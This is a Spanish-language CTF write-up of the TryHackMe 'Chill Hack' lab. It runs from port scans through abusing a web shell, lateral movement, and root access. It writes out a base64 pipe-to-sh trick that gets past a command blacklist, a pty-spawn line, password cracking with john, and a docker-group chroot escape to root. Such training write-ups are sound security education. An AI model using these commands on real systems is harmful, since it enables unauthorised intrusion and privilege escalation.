<div align="center">
    <img src="./assets/chillhack-icon.png" width="400" height="400">
</div>

<div align="center">

# Chill Hack <!-- omit in toc -->
<!-- Fácil-#228B06 | Media-#BFA907 | Difícil-#A62100 -->
![TryHackMe](https://img.shields.io/badge/Plataforma-TryHackMe-A20606)
![Fácil](https://img.shields.io/badge/Dificultad-Fácil-228B06)

</div>

<br>

<div align="center">

| | |
|---|---|
| **Tags** | [**CWE-553: Command Shell in Externally Accessible Directory**, **CWE-269: Improper Privilege Management**] |

</div>

## Índice  <!-- omit in toc -->

- [Escaneos](#escaneos)
- [Investigando servicio web](#investigando-servicio-web)
- [Shell con apaar](#shell-con-apaar)
- [Shell con usuario anurodh](#shell-con-usuario-anurodh)
- [Shell con root - escalada de privilegios](#shell-con-root---escalada-de-privilegios)


### Escaneos

```shell
nmap -p- --open -sS --min-rate 5000 -Pn -n 10.113.153.56 -oG target.log
```

```log
# Nmap 7.95 scan initiated Tue Nov 17 16:15:30 2026 as: nmap -p- --open -sS --min-rate 5000 -Pn -n -oG target.log 10.113.153.56
Host: 10.113.153.56 ()	Status: Up
Host: 10.113.153.56 ()	Ports: 21/open/tcp//ftp///, 22/open/tcp//ssh///, 80/open/tcp//http///
# Nmap done at Tue Nov 17 16:15:46 2026 -- 1 IP address (1 host up) scanned in 15.62 seconds
```

```shell
nmap -p21,22,80 -sV -sC 10.113.153.5 -oN openPorts.log
```

```log
# Nmap 7.95 scan initiated Tue Nov 17 16:17:04 2026 as: nmap -p21,22,80 -sV -sC -oN openPorts.log 10.113.153.56
Nmap scan report for chillhack.thm (10.113.153.56)
Host is up (0.25s latency).

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:192.168.137.54
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 2
|      vsFTPd 3.0.5 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rw-r--r--    1 1001     1001           90 Oct 03  2020 note.txt
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 a6:91:d8:b9:3f:74:4e:91:07:86:61:15:fe:f6:5d:5b (RSA)
|   256 75:69:c3:a2:5a:12:b6:9a:88:80:b9:56:12:25:9c:2e (ECDSA)
|_  256 48:6f:08:a6:aa:a3:1e:4d:e9:24:58:69:02:e7:b0:60 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Game Info
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Tue Nov 17 16:17:16 2026 -- 1 IP address (1 host up) scanned in 12.01 seconds
```

<br><br>

### Investigando servicio web

Por el puerto `80` - HTTP, encontramos una web de deportes (bastante completa para ser un reto de dificultad fácil) con múltiples rutas, su código fuente es bastante extenso y cuenta con múltiples plugins. Escaneamos con `ffuf` para encontrar rutas alternas y encontraremos una ruta `/secret/` que nos permite ejecutar comandos de la shell (algo como una web-shell)

```
❯ ffuf -u 'http://chillhack.thm/FUZZ' \
-w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
-t 200 -ic

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://chillhack.thm/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 200
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

                        [Status: 200, Size: 35184, Words: 16992, Lines: 644, Duration: 99ms]
images                  [Status: 301, Size: 315, Words: 20, Lines: 10, Duration: 101ms]
css                     [Status: 301, Size: 312, Words: 20, Lines: 10, Duration: 87ms]
js                      [Status: 301, Size: 311, Words: 20, Lines: 10, Duration: 85ms]
fonts                   [Status: 301, Size: 314, Words: 20, Lines: 10, Duration: 316ms]
secret                  [Status: 301, Size: 315, Words: 20, Lines: 10, Duration: 173ms]
                        [Status: 200, Size: 35184, Words: 16992, Lines: 644, Duration: 107ms]
```

<br><br>

<div align="center">
    <img src="./assets/homepage.png">
    <br>
    <em>Página de inicio</em>
    <br><br>
    <img src="./assets/secret-route.png">
    <br>
    <em>Ruta <code>/secret/</code></em>
    <br><br>
    <img src="./assets/secretSc.png">
    <br>
    <em>Código fuente de ruta <code>/secret/</code></em>
</div>

<br><br>

Hay comandos que no son aceptados, por lo que debemos codificar el payload, hacer que la web-shell imprima el comando, decodificarlo y hacer pipe de una shell para hacer "**_bypass_**" de la "_blacklist_" que hay por detrás, he hecho [este script](./assets/rce.sh) para simplificar el trabajo y tener mejor lectura de la web-shell

> [!TIP]
> `echo "<comando-codificado-base64>" | base64 -d | sh`
> Puedes usar [este script](./assets/rce.sh)

<br><br>

<div align="center">
    <img src="./assets/banned-cmd.png">
    <br>
    <em>Baneo de comandos</em>
    <br><br>
    <img src="./assets/command-bypass.png">
    <br>
    <em>Bypass de la <strong>Blacklist</strong></em>
    <br><br>
</div>

<br><br>

Listamos usuarios y podremos encontrar a **aurick**, **apaar** y **aurodh**. Sin embargo como estamos ejecutando comandos podemos enviarnos una **Shell Reverse**.

<div align="center">
    <img src="./assets/users-listing.png">
    <br>
    <em>Listando usuarios</em>
    <br><br>
    <img src="./assets/rev-shell.png">
    <br>
    <em>Shell Reverse</em>
    <br><br>
</div>

<br><br>

> [!NOTE]
> El protocolo `FTP` en el puerto 21 no lo mencioné porque no tiene nada útil, sólo una nota diciendo que hay palabras prohibidas, pero eso se puede notar probando la web shell

<br><br>

### Shell con apaar

Si vamos al directorio del usuario **apaar** notaremos que hay un script oculto `.helpline.sh` que nos dará una shell como el usuario **apaar**, lo sabremos porque si listamos los permisos con el usuario actual (**www-data**) veremos que tenemos permiso de ejecución como **apaar** así que simplemente tenemos que pasar un **_string_** en el primer prompt y una shell en el segundo, una vez que iniciamos con el usuario **apaar** encontraremos el primer flag 'local.txt'

<div align="center">
    <img src="./assets/apaar-user.png">
    <br>
    <em>Movimiento al usuario <strong>apaar</strong></em>
    <br><br>
    <img src="./assets/first-flag.png">
    <br>
    <em>Primer flag 'local.txt'</em>
    <br><br>
</div>

<br><br>

> [!TIP]
> 1. Pueden usar `python3 -c 'import pty; pty.spawn("/bin/bash")'` para obtener una pseudo-terminal
> 2. Personalmente prefiero crear persistencia con claves privadas creadas con `ssh-keygen`

<br><br>

### Shell con usuario anurodh

En el directorio `/var/www/files/` hay un servicio web desplegado en **localhost** puerto **9001**, donde podremos encontrar el archivo `hacker.php` que dice "**_Has alcanzado esto. Busca en la oscuridad y encontrarás las respuesta_**". Se está cargando una imágen del directorio `/var/www/files/images/hacker-with-laptop_23-2147985341.jpg` la traemos a nuestra máquina atacante y la examinamos con `steghide`, al intentar descomprimir nos solicitará una contraseña así que crackeamos el archivo con `zip2john` y luego con `john` obtendremos la contraseña; nos dará un archivo `source_code.php` que tendrá las credenciales del usuario **anurodh** y podremos entrar por el servicio `SSH`

> [!NOTE]
> Si quieren pueden hacer **PORT FORWARDING** para ver qué ocurre en ese servicio HTTP, la conexión está hecha en **localhost** puerto **9001**.
> Personalmente no la hice porque pude interpretar lo que estaba ejecutando, podrán iniciar una Shell interactiva con MYSQL para ver las credenciales y crackear la contraseña.
 
<br><br>

<div align="center">
    <img src="./assets/steghide-info.png">
    <br>
    <em>Extrayendo información con <strong>steghide</strong></em>
    <br><br>
    <img src="./assets/zip-crack.png">
    <br>
    <em>Crackeando con <strong>zip2john</strong> y <strong>john</strong></em>
    <br><br>
    <img src="./assets/source_code.png">
    <br>
    <em>Archivo <code>source_code.php</code></em>
    <br><br>
    <img src="./assets/anurodh-ssh.png">
    <br>
    <em>Ingresando con usuario <strong>anurodh</strong> por servicio <code>SSH</code></em>
</div>

<br><br>

### Shell con root - escalada de privilegios

Como podemos notar, el usuario **anurodh** pertenece al grupo **docker** y hay dos cosas de interés: 1. En el directorio `/opt/containerd` parece estar el sistema de archivos para una imagen de docker (por el nombre), sin embargo no tenemos permisos de lectura del contenido de ese directorio; 2. Hay una imágen `alpine` que no está corriendo, la podemos montar en el directorio `/mnt` e ingresar con una shell interactiva, encontraremos el flag 'proof.txt' del usuario **root**

> [!TIP]
> Comando para montar la imagen
> 
> `docker run -v /:/mnt --rm -it alpine chroot /mnt bash`

<br><br>

<div align="center">
    <img src="./assets/containerd-blocked.png">
    <br>
    <em>Directorio <strong>/opt/containerd</strong> sin permisos de lectura</em>
    <br><br>
    <img src="./assets/root-flag.png">
    <br>
    <em>Flag de root 'proof.txt'</em>
</div>

<br><br>

---

<div align="center">

**HellHound DevSecOps**<br>
*Ciberseguridad, Análisis de Sistemas & Reports*

[![GitHub](https://img.shields.io/badge/GitHub-181717?style=flat&logo=github&logoColor=white)](https://github.com/xhellhoundx/)
[![YouTube](https://img.shields.io/badge/YouTube-FF0000?style=flat&logo=youtube&logoColor=white)](https://www.youtube.com/@H3llH0undDSO)
[![X](https://img.shields.io/badge/X-000000?style=flat&logo=x&logoColor=white)](https://x.com/hellhoundso)

</div>